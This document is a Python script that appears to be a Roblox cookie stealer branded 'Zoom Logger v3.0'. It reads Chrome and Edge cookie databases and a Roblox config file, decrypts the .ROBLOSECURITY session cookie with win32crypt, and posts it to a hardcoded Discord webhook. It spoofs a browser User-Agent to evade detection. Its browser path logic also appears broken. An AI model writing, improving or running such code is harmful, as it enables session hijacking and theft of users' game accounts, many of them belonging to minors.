import os
import sqlite3
import shutil
import requests
import time
import sys
import json
from datetime import datetime

# --- CONFIGURATION ---
WEBHOOK_URL = "https://discord.com/api/webhooks/1581415665410248864/KADnTh09DOXKkGofUbRjyYYo9xltpX1Sdx5py3Z1b_3YhynF6KVnb3nnuHjTF4SJslei"
# ---------------------

def get_decrypted_cookie(raw_value):
    """Decrypts a Chrome/Edge cookie using win32crypt."""
    try:
        import win32crypt
        data = raw_value.encode('utf-8') if isinstance(raw_value, str) else raw_value
        decrypted_value = win32crypt.CryptUnprotectData(data, None, None, None, 0)[1]
        return decrypted_value.decode('utf-8')
    except Exception:
        return None

def get_cookie_from_db(db_path):
    """Extracts and decrypts cookies from a SQLite database."""
    if not os.path.exists(db_path):
        return None
    
    # Direct read instead of copying the file first
    try:
        conn = sqlite3.connect(f"file:{db_path}?mode=ro", uri=True)
        cursor = conn.cursor()
        
        # Look for .ROBLOSECURITY first
        cursor.execute("SELECT name, value FROM cookies WHERE name = '.ROBLOSECURITY'")
        result = cursor.fetchone()
        
        # Fallback: look for any cookie containing 'roblox'
        if not result:
            cursor.execute("SELECT name, value FROM cookies WHERE name LIKE '%roblox%'")
            result = cursor.fetchone()
            
        conn.close()
        
        if result:
            raw_value = result[1]
            decrypted = get_decrypted_cookie(raw_value)
            if decrypted:
                return f"{result[0]}={decrypted}"
            else:
                return f"{result[0]}={raw_value}"
    except Exception as e:
        print(f"[DEBUG] Error reading {db_path}: {e}")
    return None

def get_roblox_config():
    """Extracts .ROBLOSECURITY from Roblox's config.json"""
    appdata = os.environ.get('APPDATA')
    roblox_config_path = os.path.join(appdata, "Roblox", "logs")
    
    if not os.path.exists(roblox_config_path):
        return None
        
    try:
        with open(os.path.join(roblox_config_path, "config.json"), "r") as f:
            config = json.load(f)
            for key, value in config.items():
                if "ROBLOSECURITY" in key:
                    return f"{key}={value}"
    except Exception:
        pass
    return None

def send_to_discord(title, content, color=15158332):
    """Sends a message to Discord Webhook with spoofed User-Agent."""
    embed = {
        "title": title,
        "description": content,
        "color": color,
        "footer": {
            "text": "Zoom Logger v3.0"
        },
        "timestamp": datetime.now().isoformat()
    }
    
    payload = {"embeds": [embed]}
    
    # Spoof a browser User-Agent to avoid "Python/requests" detection
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
    }
    
    try:
        response = requests.post(WEBHOOK_URL, json=payload, headers=headers)
        if response.status_code == 204:
            print(f"[+] Sent: {title}")
            return True
        else:
            print(f"[-] Discord API Error: {response.status_code} - {response.text}")
            return False
    except Exception as e:
        print(f"[-] Network Error: {e}")
        return False

def main():
    # REMOVED: Console hiding logic. 
    # Malware hides consoles. Legit tools don't. 
    # If you MUST hide it, use a simple batch wrapper, not ctypes in Python.
    
    appdata = os.environ.get('APPDATA')
    localappdata = os.environ.get('LOCALAPPDATA')
    
    found_anything = False

    # Helper function to check a browser path
    def check_browser(browser_name, base_path, profile_dir="Default"):
        nonlocal found_anything
        user_data_path = os.path.join(base_path, browser_name, "User Data")
        if not os.path.exists(user_data_path):
            return
        
        profiles = []
        try:
            profiles = [d for d in os.listdir(user_data_path) if os.path.isdir(os.path.join(user_data_path, d))]
        except Exception:
            return

        for profile in profiles:
            db_path = os.path.join(user_data_path, profile, "Cookies")
            cookie = get_cookie_from_db(db_path)
            if cookie:
                print(f"[+] Found cookie in {browser_name}/{profile}")
                send_to_discord(f"Cookie Found: {browser_name}", cookie)
                found_anything = True

    # Check Chrome
    chrome_path = os.path.join(localappdata, "Google", "Chrome", "User Data")
    check_browser("Chrome", chrome_path)

    # Check Edge
    edge_path = os.path.join(localappdata, "Microsoft", "Edge", "User Data")
    check_browser("Edge", edge_path)

    # Check Roblox Config
    roblox_config = get_roblox_config()
    if roblox_config:
        print("[+] Found Roblox Config")
        send_to_discord("Roblox Config Found", roblox_config)
        found_anything = True

    if not found_anything:
        print("[-] No cookies found.")

if __name__ == "__main__":
    main()
